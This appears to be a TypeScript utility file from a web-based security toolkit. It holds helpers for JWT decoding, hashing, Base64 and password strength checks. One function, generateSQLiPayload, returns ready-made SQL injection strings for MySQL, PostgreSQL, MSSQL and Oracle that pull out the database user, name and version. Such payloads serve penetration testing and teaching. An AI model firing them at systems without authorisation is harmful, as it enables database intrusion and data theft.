import { clsx, type ClassValue } from "clsx"
import { twMerge } from "tailwind-merge"
import SparkMD5 from "spark-md5"

export function cn(...inputs: ClassValue[]) {
  return twMerge(clsx(inputs))
}

function decodeBase64Url(str: string): string {
  const base64 = str.replace(/-/g, '+').replace(/_/g, '/');
  const padded = base64.padEnd(base64.length + ((4 - (base64.length % 4)) % 4), '=');
  return decodeBase64(padded);
}

export function decodeJWT(token: string) {
  try {
    // Browser-compatible JWT decoding with base64url padding & UTF-8 support
    const parts = token.trim().split('.');
    if (parts.length !== 3) {
      throw new Error("Invalid JWT token format");
    }

    const header = JSON.parse(decodeBase64Url(parts[0]));
    const payload = JSON.parse(decodeBase64Url(parts[1]));
    const signature = parts[2];

    return {
      header,
      payload,
      signature
    };
  } catch (error) {
    throw new Error("Failed to decode JWT token");
  }
}

export async function generateHash(input: string, algorithm: string) {
  try {
    const algo = algorithm.toLowerCase();
    if (algo === 'md5') {
      return SparkMD5.hash(input);
    }

    // Browser-compatible hashing using Web Crypto API
    const encoder = new TextEncoder();
    const data = encoder.encode(input);
    
    let hashAlgorithm: string;
    switch (algo) {
      case 'sha1':
        hashAlgorithm = 'SHA-1';
        break;
      case 'sha256':
        hashAlgorithm = 'SHA-256';
        break;
      case 'sha512':
        hashAlgorithm = 'SHA-512';
        break;
      default:
        throw new Error("Unsupported hash algorithm");
    }

    const hashBuffer = await crypto.subtle.digest(hashAlgorithm, data);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
  } catch (error) {
    throw new Error("Failed to generate hash");
  }
}

export function encodeBase64(input: string) {
  try {
    const bytes = new TextEncoder().encode(input);
    let binary = '';
    for (let i = 0; i < bytes.length; i++) {
      binary += String.fromCharCode(bytes[i]);
    }
    return btoa(binary);
  } catch (error) {
    throw new Error("Failed to encode Base64");
  }
}

export function decodeBase64(input: string) {
  try {
    const binary = atob(input.trim());
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }
    return new TextDecoder().decode(bytes);
  } catch (error) {
    throw new Error("Failed to decode Base64");
  }
}

export function checkPasswordStrength(password: string) {
  const checks = {
    length: password.length >= 12,
    uppercase: /[A-Z]/.test(password),
    lowercase: /[a-z]/.test(password),
    numbers: /\d/.test(password),
    special: /[!@#$%^&*(),.?":{}|<>]/.test(password)
  };

  const score = Object.values(checks).filter(Boolean).length;
  let strength = "Very Weak";
  
  if (score >= 4) strength = "Strong";
  else if (score >= 3) strength = "Medium";
  else if (score >= 2) strength = "Weak";

  return {
    strength,
    score: (score / 5) * 100,
    checks
  };
}

export function generateSQLiPayload(dbType: string, attackType: string) {
  const payloads = {
    mysql: {
      "union-based": "' UNION SELECT 1,2,3,4,user(),database(),version()--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND sleep(5)--",
      "error-based": "' AND extractvalue(1,concat(0x7e,version(),0x7e))--"
    },
    postgresql: {
      "union-based": "' UNION SELECT 1,2,3,4,user,current_database(),version()--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND pg_sleep(5)--",
      "error-based": "' AND cast(version() as int)--"
    },
    mssql: {
      "union-based": "' UNION SELECT 1,2,3,4,user_name(),db_name(),@@version--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' WAITFOR DELAY '00:00:05'--",
      "error-based": "' AND 1=convert(int,@@version)--"
    },
    oracle: {
      "union-based": "' UNION SELECT 1,2,3,4,user,sys_context('userenv','db_name'),banner FROM v$version--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND dbms_lock.sleep(5)=1--",
      "error-based": "' AND ctxsys.drithsx.sn(user,(select banner from v$version where rownum=1))=1--"
    }
  };

  return payloads[dbType as keyof typeof payloads]?.[attackType as keyof typeof payloads["mysql"]] || 
         "Invalid database type or attack type";
}

export function formatDate(dateString: string) {
  return new Date(dateString).toLocaleDateString("en-US", {
    year: "numeric",
    month: "short",
    day: "numeric"
  });
}

export function generateId() {
  return Math.random().toString(36).substr(2, 9);
}
